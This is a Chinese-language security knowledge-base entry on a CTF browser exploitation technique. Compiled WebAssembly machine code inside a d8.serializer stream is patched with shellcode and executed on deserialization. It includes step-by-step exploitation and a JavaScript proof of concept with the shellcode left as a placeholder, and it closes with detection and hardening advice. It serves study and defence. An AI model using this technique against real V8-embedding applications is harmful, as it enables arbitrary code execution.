---
id: binary-pwn-browser-d8-serializer-wasm-module-code-patch-shellcode
title: d8.serializer 暴露的 WasmModule 序列化绕过信任边界：改写序列化流中 TurboFan 已编译代码为 shellcode，反序列化调用即执行
type: scenario
domain: binary
path: binary/pwn/browser
technique: d8-serializer-wasm-module-turbofan-code-patch-shellcode
aliases:
- d8.serializer
- ValueSerializer WasmModule
- WasmModule 反序列化
- TurboFan 机器码改 shellcode
- V8 序列化信任边界
- dddddddd
tags:
- v8
- d8
- webassembly
- serializer
- turbofan
- shellcode
- pwn
- sandbox
cve: []
severity: high
confidence: high
status: verified
created: '2026-11-14'
updated: '2026-11-14'
verification:
  verified_by: verifier-V728
  verified_at: '2026-11-14T05:27:53+08:00'
  notes: 已对照原文 dddddddd 及 PoC 核对：d8.serializer 保留、补丁恢复 ValueSerializer 的 WasmModule 反序列化、序列化流含 TurboFan 编译代码、64646 次调用触发编译、搜索 55 48 89 E5 覆写 shellcode 后 deserialize 调用导出函数，均与原文一致；原文未标记版本。PoC 未独立执行
---

## 一句话结论

D8 shell 暴露了 `d8.serializer`（ValueSerializer/ValueDeserializer），且修补后的实现仍支持序列化/反序列化 `WebAssembly.Module`；序列化流中保存的是 Wasm 编译产物（含 TurboFan 生成的机器码），反序列化方默认信任这段代码。攻击者把序列化字节里已编译函数的机器码改写成 shellcode，再 `d8.serializer.deserialize(...)` 得到 module 并调用导出函数，即可在 d8 进程内执行任意代码。

## 原理

- **序列化器的信任假设**：`ValueSerializer` 用于同进程/受信场景快速保存与恢复堆对象；WasmModule 的序列化结果包含编译后的代码与元数据，反序列化时 `ValueDeserializer` 直接按字节恢复可执行代码，不重新验证代码段是否与源 Wasm 一致。
- **可定位的机器码特征**：Wasm 函数的 TurboFan 编译产物常以固定序言开头（x86-64 常见 `55 48 89 E5`，即 `push rbp; mov rbp,rsp`）。攻击者在序列化字节流中搜索该特征即可定位代码段，把一段等长/更短的 shellcode 覆盖到该位置（多余字节用 NOP 填充），其余元数据保持不变。
- **为什么能执行**：反序列化后的 `WebAssembly.Instance` 导出函数入口就指向被改写的代码页；调用导出函数时 CPU 直接执行攻击者写入的机器码。序列化器不做哈希/签名校验，因此“可写序列化字节”等价于“可写可执行代码”。
- **前提**：d8 构建保留了 `d8.serializer`（CTF 题目显式暴露），且修复/补丁重新允许了 WasmModule 的序列化（历史上该类曾因安全问题被限制）；攻击者能在 d8 中执行任意 JS（题目本身提供 JS 执行环境）。
- **与普通 V8 漏洞的区别**：这里没有利用 JIT 类型混淆或内存破坏，而是滥用“序列化格式中的代码段被无条件信任”这一逻辑缺陷，绕过 JS/Wasm 的代码完整性假设。

## 触发条件

- 目标为带 `d8.serializer` 的 d8 shell，且该版本允许序列化/反序列化 `WebAssembly.Module`。
- 攻击者能在 d8 中执行任意 JavaScript（例如题目直接运行用户脚本），并可调用导出的 Wasm 函数。
- 序列化流中的机器码可被定位与改写（无签名/完整性校验）。
- 架构/编译选项与 shellcode 匹配（x86-64 示例）。

## 利用步骤

1. 在 d8 中构造一个简单的 WasmModule（含导出函数），多次调用使 TurboFan 完成优化/编译，确保序列化结果中包含稳定的机器码。
2. `let sb = d8.serializer.serialize(wasmModule);` 得到 ArrayBuffer，转成 `Uint8Array` 便于搜索。
3. 在字节流中搜索已编译函数序言特征（如 `55 48 89 E5`），命中处即为可执行代码段。
4. 把 shellcode（读取 flag/反弹 shell 的机器码）覆盖到该位置，长度不足时保持后续字节为无害指令（NOP），不破坏序列化结构。
5. 构造 `new WebAssembly.Instance(d8.serializer.deserialize(new Uint8Array(patched).buffer)).exports.thefunc();` 的脚本并在 d8 中执行；导出函数被调用时执行 shellcode。
6. 对远端目标通过 stdin/脚本参数把该 JS 送入 d8，拿到命令执行结果。

## PoC

```javascript
const shellCode = new Uint8Array([/* 读取 /flag 或反弹 shell 的 x86-64 shellcode */]);
const wasmCode = new Uint8Array([/* 最小合法 wasm 模块，导出 thefunc */]);
const wasmModule = new WebAssembly.Module(wasmCode);
const inst = new WebAssembly.Instance(wasmModule);
const main = inst.exports.thefunc;
for (let i = 0; i < 64646; i++) main(123);   // 触发优化/编译，保证序列化含机器码

let sb = d8.serializer.serialize(wasmModule);
let s = new Uint8Array(sb);
for (let i = 0; i < s.length; i++) {
  if (s[i] === 0x55 && s[i+1] === 0x48 && s[i+2] === 0x89 && s[i+3] === 0xE5) {
    for (let j = 0; j < shellCode.length; j++) s[i+j] = shellCode[j];
    break;
  }
}
// 生成二次执行脚本：反序列化后调用导出函数
console.log(`new WebAssembly.Instance(d8.serializer.deserialize(new Uint8Array([${Array.from(s)}]).buffer)).exports.thefunc();`);
```

说明：结构复现的通用 payload，shellcode 与 Wasm 模块按目标架构/环境生成；仅用于授权测试，不执行。

## 变体与关联

- 变体：搜索特征不只函数序言，也可定位跳转表/代码对象头；AArch64 使用对应序言与 shellcode。
- 变体：若 `d8.serializer` 不直接暴露，可从宿主嵌入 V8 的应用中寻找等价的 ValueSerializer 使用点（缓存/持久化 Wasm）。
- 变体：不执行 shellcode 也可修改序列化代码为任意 Wasm 语义，绕过上层业务对“已编译模块来自可信源”的假设。
- 关联：[[binary-pwn-browser-v8-wasm-lazycompile-jump-table-start-control-flow-hijack]]（Wasm 编译/跳转表相关的控制流劫持）；[[code-analysis-reverse-unpacking-v8-code-cache-disassembler-patch]]（V8 代码缓存/字节码的解析与改写）。
- 边界：未暴露 serializer、WasmModule 序列化被禁用、序列化格式带校验/签名、或目标架构与 shellcode 不匹配时失效；依赖优化触发保证机器码存在。

## 检测与防御

- **移除/限制**：生产环境不要暴露 d8.serializer 或 ValueSerializer 接口给不可信输入；对 WasmModule 序列化做完整性校验（哈希/签名）并拒绝跨信任域的反序列化。
- **反序列化安全**：把序列化流视为不可信代码，不要直接映射为可执行页；反序列化后重新编译/验证或仅允许受信缓存。
- **检测**：序列化字节中出现 shellcode 特征/异常机器码改动、d8 进程中 Wasm 代码页被写入、脚本调用 `d8.serializer.deserialize` 处理外部数据。
- **加固**：启用 V8 sandbox/W^X 与 CFI，限制代码页写入；CTF 外不要让浏览器/嵌入 V8 的应用接受第三方序列化缓存。
